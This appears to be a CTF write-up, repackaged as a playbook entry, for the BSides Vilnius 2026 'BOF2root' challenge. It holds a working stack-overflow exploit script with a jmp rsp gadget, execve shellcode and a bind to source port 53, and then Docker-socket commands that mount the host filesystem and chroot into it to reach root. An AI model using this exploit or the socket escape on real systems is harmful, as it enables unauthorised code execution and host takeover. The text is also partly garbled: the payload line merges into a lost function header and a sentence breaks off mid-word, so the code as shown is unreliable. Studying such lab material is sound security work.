# BOF2root

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B38F79172F173E6A`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2026/bsides-vilnius/pwn/bof2root/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/pwn/bof2root/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

The gateway service was hidden behind a source-port ACL — it only answered connections originating from source port 53. Once I bound my client socket to port 53, the provided adminpanel binary fell to a textbook stack overflow into an executable stack (jmp rsp + shellcode). The shell landed inside a Docker container whose user was in the dockersock group, so the Docker socket became a read-only window onto the host filesystem — enough to collect all four flags.

## Concept

Reproduce the documented solution for BOF2root and recover the flag.

## Objective

Reproduce the documented solution for BOF2root and recover the flag.

## Prerequisites

- Python 3 (raw sockets with a pinned source port; no pwntools needed) A bit of shellcode and one jmp rsp gadget The Docker CLI, reachable from inside the container via the socket

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Step 2: Overflow into an executable stack
- Step 3: The Docker socket is the real root
- Flags

## Tools

python, pwntools, docker

## Phases

### analysis: Step 2: Overflow into an executable stack

The adminpanel ELF was the easy part once I could reach it: non-PIE, executable stack, and a function that reads 0x100 bytes into a 0x40 buffer. With a jmp rsp gadget sitting at 0x401210, the recipe is the most classic one there is — 72 bytes of padding, the gadget address, then /bin/sh shellcode placed right where rsp points after the return.

```python
import select
import socket
import struct
import time

HOST = "{target_ip}"
PORT = 8443
SOURCE_PORT = 53
JMP_RSP = 0x401210

SHELLCODE = bytes.fromhex(
    "4831f65648bf2f62696e2f2f736857545f6a3b58990f05"
)
PAYLOAD = b"A" * 72 + struct.pack(" str:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    if hasattr(socket, "SO_REUSEPORT"):
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
    sock.settimeout(8)
    sock.bind(("", SOURCE_PORT))
    sock.connect((HOST, PORT))

    sock.recv(4096)
    sock.sendall(PAYLOAD)
    time.sleep(0.3)
    sock.recv(4096)
    sock.sendall((command + "\n").encode())

    output = b""
    sock.setblocking(False)
    deadline = time.time() + timeout
    while time.time() < deadline:
        readable, _, _ = select.select([sock], [], [], 0.5)
        if readable:
            chunk = sock.recv(32768)
            if not chunk:
                break
            output += chunk
    sock.close()
    return output.decode("latin1", errors="replace")
```

**Expected:** return.

### analysis: Step 3: The Docker socket is the real root

The shell landed as user ctf *inside a container*, not on the host. But id showed membership in the dockersock group — and access to the Docker socket is effectively root on the host. From there I could launch throwaway containers that mount the host filesystem read-only (-v /:/host:ro) and read whatever I wanted. The only wrinkle: the root flag was an *executable* at /host/root/root_flag, and running it directly failed on a GLIBC mismatch (container runtime vs host binary). The fix was to chroo

```python
command = r'''
echo __BOF__
cat /home/ctf/bof.txt

echo __USER__
docker run --rm --network none -v /:/host:ro --entrypoint /bin/sh a90625cff106 -c '
  grep -aoh "BSIDES{[^}]*}" /host/home/ubuntu/user.txt
'

echo __DOCKER__
docker run --rm --network none -v /:/host:ro --entrypoint /bin/sh a90625cff106 -c '
  find /host -path /host/proc -prune -o -path /host/sys -prune -o -path /host/dev -prune -o -name docker.txt -print 2>/dev/null |
  head -1 |
  while read f; do grep -aoh "BSIDES{[^}]*}" "$f"; done
'

echo __ROOT__
docker run --rm --network none -v /:/host:ro --entrypoint /bin/sh a90625cff106 -c '
  chroot /host /root/root_flag 2>/dev/null | grep -aoh "BSIDES{[^}]*}"
'
'''

print(run_remote(command))
```

**Expected:** showed membership in the dockersock group — and access to the Docker socket is effectively root on the host.

### flag_recovery: Flags

← Back to BSides Vilnius 2026

**Expected:** bof.txt:    <REDACTED_FLAG>
docker.txt: <REDACTED_FLAG>
user.txt:   <REDACTED_FLAG>
root.txt:   <REDACTED_FLAG>

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2026/bsides-vilnius/pwn/bof2root/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2026/bsides-vilnius/pwn/bof2root/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
